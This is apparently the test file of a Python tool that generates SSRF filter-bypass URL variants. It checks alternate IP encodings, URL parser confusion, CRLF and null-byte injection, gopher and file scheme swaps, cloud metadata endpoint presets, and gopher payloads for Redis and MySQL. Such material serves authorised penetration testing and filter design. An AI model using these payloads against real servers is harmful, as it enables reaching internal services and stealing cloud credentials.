from __future__ import annotations

from urllib.parse import urlsplit

import pytest

from ssrf_tui.transforms import BUILTIN_TRANSFORM_CLASSES
from ssrf_tui.transforms.redirect import OpenRedirectParam, Redirect302Param
from ssrf_tui.transforms.url_parsing import ProtocolRelative


def apply(transform_id: str, target: str) -> str:
    for transform_class in BUILTIN_TRANSFORM_CLASSES:
        if transform_class.id == transform_id:
            return transform_class().apply(target)
    raise AssertionError(f"missing transform {transform_id}")


def test_builtin_count_and_unique_ids() -> None:
    assert len(BUILTIN_TRANSFORM_CLASSES) >= 60
    ids = [transform.id for transform in BUILTIN_TRANSFORM_CLASSES]
    assert len(ids) == len(set(ids))
    assert len([item for item in BUILTIN_TRANSFORM_CLASSES if item.category == "ip"]) >= 20


def test_every_transform_has_reference_metadata() -> None:
    for transform_class in BUILTIN_TRANSFORM_CLASSES:
        assert transform_class.id
        assert transform_class.name
        assert transform_class.description
        assert transform_class.risk_note
        assert transform_class.example
        assert isinstance(transform_class.applicable_when, list)
        assert isinstance(transform_class.protocol_scope, list)
        assert transform_class.protocol_scope
        assert isinstance(transform_class.output_protocols, list)
        assert transform_class.output_protocols


def test_every_transform_applies_without_io() -> None:
    samples = [
        "http://127.0.0.1:8080/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://example.com/fetch?url=http://127.0.0.1/",
        "//127.0.0.1/",
        "127.0.0.1/admin",
    ]
    for transform_class in BUILTIN_TRANSFORM_CLASSES:
        transform = transform_class()
        for sample in samples:
            result = transform.apply(sample)
            assert isinstance(result, str)


def test_acceptance_decimal_ip_and_userinfo() -> None:
    decimal = apply("decimal_ip", "http://127.0.0.1:8080/admin")
    assert decimal == "http://2130706433:8080/admin"

    with_userinfo = apply("at_userinfo", decimal)
    assert with_userinfo == "http://2130706433:8080@example.com/admin"
    parsed = urlsplit(with_userinfo)
    assert parsed.hostname == "example.com"
    assert parsed.path == "/admin"


def test_reverse_at_preserves_internal_target() -> None:
    assert (
        apply("at_reverse_confusion", "http://127.0.0.1:8080/admin")
        == "http://example.com@127.0.0.1:8080/admin"
    )
    decimal_then_at = apply(
        "at_reverse_confusion", apply("decimal_ip", "http://127.0.0.1:8080/admin")
    )
    assert decimal_then_at == "http://example.com@2130706433:8080/admin"
    parsed = urlsplit(decimal_then_at)
    assert parsed.hostname == "2130706433"
    assert parsed.username == "example.com"


@pytest.mark.parametrize(
    ("transform_id", "expected"),
    [
        ("octal_ip", "http://0177.0.0.1:8080/admin"),
        ("hex_ip", "http://0x7f.0.0.1:8080/admin"),
        ("mixed_radix_ip", "http://0x7f.00.0.01:8080/admin"),
        ("dotted_short_ip", "http://127.1:8080/admin"),
        ("octal_short_ip", "http://0177.1:8080/admin"),
        ("hex_single_ip", "http://0x7f000001:8080/admin"),
        ("leading_zero_ip", "http://127.000.000.001:8080/admin"),
        ("ipv6_loopback", "http://[::1]:8080/admin"),
        ("ipv6_mapped_ipv4", "http://[::ffff:127.0.0.1]:8080/admin"),
        ("ipv6_compatible_ipv4", "http://[::127.0.0.1]:8080/admin"),
        ("ipv6_expanded", "http://[0:0:0:0:0:0:0:1]:8080/admin"),
        ("metadata_ip", "http://169.254.169.254:8080/admin"),
    ],
)
def test_ip_representation_variants(transform_id: str, expected: str) -> None:
    assert apply(transform_id, "http://127.0.0.1:8080/admin") == expected


def test_ip_transforms_accept_previously_transformed_hosts() -> None:
    # The pipeline should be able to stack alternative IPv4 spellings.
    assert (
        apply("decimal_ip", "http://0x7f.0.0.1:8080/admin")
        == "http://2130706433:8080/admin"
    )
    assert (
        apply("ipv6_mapped_ipv4", "http://2130706433:8080/admin")
        == "http://[::ffff:127.0.0.1]:8080/admin"
    )
    assert apply("decimal_ip", "http://example.com:8080/admin") == "http://example.com:8080/admin"


@pytest.mark.parametrize(
    ("transform_id", "expected"),
    [
        ("at_userinfo", "http://127.0.0.1:8080@example.com/admin"),
        ("at_reverse_confusion", "http://example.com@127.0.0.1:8080/admin"),
        ("multi_at", "http://a@b@127.0.0.1:8080/admin"),
        ("fragment_truncate", "http://127.0.0.1:8080/admin#@example.com"),
        ("query_confusion", "http://127.0.0.1:8080/admin?@example.com"),
        ("semicolon_path_param", "http://127.0.0.1:8080;/admin"),
        ("backslash_confusion", "http://127.0.0.1:8080\\@example.com/admin"),
        ("double_backslash", "http://127.0.0.1:8080\\\\example.com/admin"),
        ("protocol_relative", "//127.0.0.1:8080/admin"),
        ("no_scheme", "127.0.0.1:8080/admin"),
        ("mixed_case_scheme", "HtTp://127.0.0.1:8080/admin"),
        ("extra_slash", "http:///127.0.0.1:8080/admin"),
        ("leading_ctrl_char", "http://127.0.0.1:8080/%09admin"),
        ("crlf_injection", "http://127.0.0.1:8080/admin%0d%0aHost:example.com"),
        ("tab_character", "http://127.0.0.1:8080%09/admin"),
        ("null_byte", "http://127.0.0.1:8080%00.example.com/admin"),
        ("omit_port", "http://127.0.0.1/admin"),
        ("at_encoded", "http://example.com%40127.0.0.1:8080/admin"),
        ("backslash_encoded", "http://127.0.0.1:8080%5c@example.com/admin"),
    ],
)
def test_url_parsing_variants(transform_id: str, expected: str) -> None:
    assert apply(transform_id, "http://127.0.0.1:8080/admin") == expected


def test_protocol_variants() -> None:
    assert apply("scheme_gopher", "http://127.0.0.1:6379/info") == "gopher://127.0.0.1:6379/info"
    assert apply("scheme_dict", "http://127.0.0.1:6379/info") == "dict://127.0.0.1:6379/info"
    assert apply("scheme_file", "http://127.0.0.1/etc/passwd") == "file:///etc/passwd"
    assert apply("scheme_jar", "http://127.0.0.1/") == "jar:http://127.0.0.1/"
    assert apply("scheme_case_variant", "gopher://127.0.0.1/") == "Gopher://127.0.0.1/"
    assert apply("scheme_double_write", "http://127.0.0.1/") == "hthttp://tp://127.0.0.1/"
    assert apply("scheme_encoded_protocol", "http://127.0.0.1/") == "http%3A%2F%2F127.0.0.1/"
    assert (
        apply("scheme_http_unix", "http://127.0.0.1:8080/containers/json")
        == "http+unix://%2Fvar%2Frun%2Fdocker.sock/containers/json"
    )


def test_encoding_variants() -> None:
    assert apply("single_url_encode", "http://127.0.0.1/") == "http%3A%2F%2F127.0.0.1%2F"
    assert (
        apply("double_url_encode", "http://127.0.0.1/")
        == "http%253A%252F%252F127.0.0.1%252F"
    )
    assert apply("partial_path_encode", "http://127.0.0.1/admin") == "http://127.0.0.1/%61dmin"
    assert (
        apply("full_path_encode", "http://127.0.0.1/admin")
        == "http://127.0.0.1/%61%64%6D%69%6E"
    )
    assert apply("unicode_path_encode", "http://127.0.0.1/admin") == "http://127.0.0.1/%u0061dmin"
    assert (
        apply("utf8_overlong_slash", "http://127.0.0.1/admin")
        == "http://127.0.0.1%c0%afadmin"
    )
    assert (
        apply("percent_case_mixed", "http://127.0.0.1/admin")
        == "http://127.0.0.1%2f%61%64%6D%69%6E"
    )
    assert (
        apply("dot_encoded_traversal", "http://127.0.0.1/admin")
        == "http://127.0.0.1/%2e%2e/admin"
    )
    assert apply("slash_encoded", "http://127.0.0.1/admin") == "http://127.0.0.1%2fadmin"
    assert (
        apply("query_value_encoded", "http://example.com/fetch?url=http://127.0.0.1/")
        == "http://example.com/fetch?url=http%3A%2F%2F127.0.0.1%2F"
    )
    assert apply("base64_param", "http://127.0.0.1/") == "?url=aHR0cDovLzEyNy4wLjAuMS8="
    assert (
        apply("hex_param", "http://127.0.0.1/")
        == "?url=0x687474703a2f2f3132372e302e302e312f"
    )
    assert apply("colon_encoded", "http://127.0.0.1:8080/") == "http://127.0.0.1%3a8080/"


def test_redirect_and_host_variants() -> None:
    assert apply("redirect_302_param", "http://127.0.0.1/") == "?redirect=http://127.0.0.1/"
    assert apply("open_redirect_param", "http://127.0.0.1/") == "?next=http://127.0.0.1/"
    assert apply("redirect_protocol_relative", "http://127.0.0.1/") == "?next=//127.0.0.1/"
    assert apply("localhost_variant", "http://127.0.0.1:8080/admin") == "http://localhost:8080/admin"
    assert apply("localhost_trailing_dot", "http://127.0.0.1/") == "http://localhost./"
    assert apply("localhost_uppercase", "http://127.0.0.1/") == "http://LOCALHOST/"
    assert apply("trailing_dot_host", "http://127.0.0.1/") == "http://127.0.0.1./"
    assert apply("host_header_hint", "http://127.0.0.1:8080/admin") == "Host: 127.0.0.1:8080"
    assert apply("x_forwarded_for_hint", "http://127.0.0.1/") == "X-Forwarded-For: 127.0.0.1"
    assert apply("subdomain_splice", "http://127.0.0.1:8080/") == "http://127.0.0.1.example.com:8080/"
    assert apply("dns_rebinding_placeholder", "http://127.0.0.1/admin") == "http://{rebind-domain}/admin"


def test_cloud_presets_are_inert_templates() -> None:
    assert (
        apply("preset_aws_imdsv1", "http://anything/")
        == "http://169.254.169.254/latest/meta-data/"
    )
    assert (
        apply("preset_gcp_metadata", "http://anything/")
        == "http://metadata.google.internal/computeMetadata/v1/"
    )
    assert (
        apply("preset_azure_metadata", "http://anything/")
        == "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
    )
    assert (
        apply("preset_aliyun_metadata", "http://anything/")
        == "http://100.100.100.200/latest/meta-data/"
    )
    assert apply("preset_redis", "http://anything/") == "gopher://127.0.0.1:6379/_INFO"
    assert apply("preset_mysql", "http://anything/") == "gopher://127.0.0.1:3306/_..."
    assert apply("preset_fastcgi", "http://anything/") == "gopher://127.0.0.1:9000/_..."
    header = apply("preset_aws_imdsv2_hint", "http://anything/")
    assert header.startswith("X-aws-ec2-metadata-token:")


def test_redirect_params_are_composable() -> None:
    first = OpenRedirectParam().apply("http://127.0.0.1:8080/admin")
    second = Redirect302Param().apply(first)
    assert second == (
        "?next=http://127.0.0.1:8080/admin&redirect=http://127.0.0.1:8080/admin"
    )
    assert (
        ProtocolRelative().apply("?redirect=http://metadata.google.internal/admin")
        == "?redirect=//metadata.google.internal/admin"
    )


def test_hints_are_recognised_as_hint_only() -> None:
    hint_ids = {cls.id for cls in BUILTIN_TRANSFORM_CLASSES if cls.hint_only}
    assert {"location_header_hint", "dns_rebinding_hint", "short_link_placeholder"} <= hint_ids
    assert "host_header_hint" in hint_ids
    assert "x_forwarded_for_hint" in hint_ids
